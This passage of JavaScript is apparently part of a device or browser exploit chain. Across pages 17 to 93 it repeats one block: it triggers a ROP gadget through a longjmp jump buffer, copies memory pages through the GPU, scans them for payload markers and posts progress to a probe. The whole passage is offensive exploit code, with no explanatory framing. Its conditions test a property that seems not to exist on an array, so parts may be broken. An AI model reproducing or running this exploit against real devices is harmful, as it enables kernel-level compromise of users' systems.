      p12_setup_gpu_copy(p12fdPageVa(17), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[17] = ss;
      if (ss.pays > 0) p12fdPayPages.push(17);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(18), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[18] = ss;
      if (ss.pays > 0) p12fdPayPages.push(18);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(19), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[19] = ss;
      if (ss.pays > 0) p12fdPayPages.push(19);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(20), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[20] = ss;
      if (ss.pays > 0) p12fdPayPages.push(20);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(21), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[21] = ss;
      if (ss.pays > 0) p12fdPayPages.push(21);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(22), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[22] = ss;
      if (ss.pays > 0) p12fdPayPages.push(22);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(23), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[23] = ss;
      if (ss.pays > 0) p12fdPayPages.push(23);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(24), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[24] = ss;
      if (ss.pays > 0) p12fdPayPages.push(24);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(25), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[25] = ss;
      if (ss.pays > 0) p12fdPayPages.push(25);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(26), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[26] = ss;
      if (ss.pays > 0) p12fdPayPages.push(26);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(27), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[27] = ss;
      if (ss.pays > 0) p12fdPayPages.push(27);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(28), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[28] = ss;
      if (ss.pays > 0) p12fdPayPages.push(28);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(29), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[29] = ss;
      if (ss.pays > 0) p12fdPayPages.push(29);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(30), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[30] = ss;
      if (ss.pays > 0) p12fdPayPages.push(30);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(31), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[31] = ss;
      if (ss.pays > 0) p12fdPayPages.push(31);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(32), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[32] = ss;
      if (ss.pays > 0) p12fdPayPages.push(32);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(33), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[33] = ss;
      if (ss.pays > 0) p12fdPayPages.push(33);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(34), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[34] = ss;
      if (ss.pays > 0) p12fdPayPages.push(34);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(35), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[35] = ss;
      if (ss.pays > 0) p12fdPayPages.push(35);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(36), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[36] = ss;
      if (ss.pays > 0) p12fdPayPages.push(36);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(37), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[37] = ss;
      if (ss.pays > 0) p12fdPayPages.push(37);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(38), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[38] = ss;
      if (ss.pays > 0) p12fdPayPages.push(38);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(39), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[39] = ss;
      if (ss.pays > 0) p12fdPayPages.push(39);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(40), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[40] = ss;
      if (ss.pays > 0) p12fdPayPages.push(40);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(41), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[41] = ss;
      if (ss.pays > 0) p12fdPayPages.push(41);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(42), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[42] = ss;
      if (ss.pays > 0) p12fdPayPages.push(42);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(43), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[43] = ss;
      if (ss.pays > 0) p12fdPayPages.push(43);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(44), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[44] = ss;
      if (ss.pays > 0) p12fdPayPages.push(44);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(45), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[45] = ss;
      if (ss.pays > 0) p12fdPayPages.push(45);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(46), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[46] = ss;
      if (ss.pays > 0) p12fdPayPages.push(46);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(47), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[47] = ss;
      if (ss.pays > 0) p12fdPayPages.push(47);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(48), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[48] = ss;
      if (ss.pays > 0) p12fdPayPages.push(48);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(49), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[49] = ss;
      if (ss.pays > 0) p12fdPayPages.push(49);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(50), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[50] = ss;
      if (ss.pays > 0) p12fdPayPages.push(50);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(51), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[51] = ss;
      if (ss.pays > 0) p12fdPayPages.push(51);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(52), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[52] = ss;
      if (ss.pays > 0) p12fdPayPages.push(52);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(53), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[53] = ss;
      if (ss.pays > 0) p12fdPayPages.push(53);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(54), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[54] = ss;
      if (ss.pays > 0) p12fdPayPages.push(54);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(55), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[55] = ss;
      if (ss.pays > 0) p12fdPayPages.push(55);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(56), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[56] = ss;
      if (ss.pays > 0) p12fdPayPages.push(56);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(57), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[57] = ss;
      if (ss.pays > 0) p12fdPayPages.push(57);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(58), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[58] = ss;
      if (ss.pays > 0) p12fdPayPages.push(58);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(59), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[59] = ss;
      if (ss.pays > 0) p12fdPayPages.push(59);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(60), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[60] = ss;
      if (ss.pays > 0) p12fdPayPages.push(60);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(61), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[61] = ss;
      if (ss.pays > 0) p12fdPayPages.push(61);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(62), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[62] = ss;
      if (ss.pays > 0) p12fdPayPages.push(62);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(63), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[63] = ss;
      if (ss.pays > 0) p12fdPayPages.push(63);
      probePost('p12fd-scan-progress', 'p=63|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(64), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[64] = ss;
      if (ss.pays > 0) p12fdPayPages.push(64);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(65), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[65] = ss;
      if (ss.pays > 0) p12fdPayPages.push(65);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(66), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[66] = ss;
      if (ss.pays > 0) p12fdPayPages.push(66);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(67), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[67] = ss;
      if (ss.pays > 0) p12fdPayPages.push(67);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(68), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[68] = ss;
      if (ss.pays > 0) p12fdPayPages.push(68);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(69), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[69] = ss;
      if (ss.pays > 0) p12fdPayPages.push(69);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(70), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[70] = ss;
      if (ss.pays > 0) p12fdPayPages.push(70);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(71), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[71] = ss;
      if (ss.pays > 0) p12fdPayPages.push(71);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(72), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[72] = ss;
      if (ss.pays > 0) p12fdPayPages.push(72);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(73), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[73] = ss;
      if (ss.pays > 0) p12fdPayPages.push(73);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(74), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[74] = ss;
      if (ss.pays > 0) p12fdPayPages.push(74);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(75), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[75] = ss;
      if (ss.pays > 0) p12fdPayPages.push(75);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(76), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[76] = ss;
      if (ss.pays > 0) p12fdPayPages.push(76);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(77), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[77] = ss;
      if (ss.pays > 0) p12fdPayPages.push(77);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(78), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[78] = ss;
      if (ss.pays > 0) p12fdPayPages.push(78);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(79), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[79] = ss;
      if (ss.pays > 0) p12fdPayPages.push(79);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(80), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[80] = ss;
      if (ss.pays > 0) p12fdPayPages.push(80);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(81), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[81] = ss;
      if (ss.pays > 0) p12fdPayPages.push(81);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(82), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[82] = ss;
      if (ss.pays > 0) p12fdPayPages.push(82);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(83), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[83] = ss;
      if (ss.pays > 0) p12fdPayPages.push(83);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(84), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[84] = ss;
      if (ss.pays > 0) p12fdPayPages.push(84);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(85), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[85] = ss;
      if (ss.pays > 0) p12fdPayPages.push(85);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(86), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[86] = ss;
      if (ss.pays > 0) p12fdPayPages.push(86);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(87), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[87] = ss;
      if (ss.pays > 0) p12fdPayPages.push(87);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(88), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[88] = ss;
      if (ss.pays > 0) p12fdPayPages.push(88);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(89), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[89] = ss;
      if (ss.pays > 0) p12fdPayPages.push(89);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(90), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[90] = ss;
      if (ss.pays > 0) p12fdPayPages.push(90);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(91), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[91] = ss;
      if (ss.pays > 0) p12fdPayPages.push(91);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(92), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[92] = ss;
      if (ss.pays > 0) p12fdPayPages.push(92);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(93), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
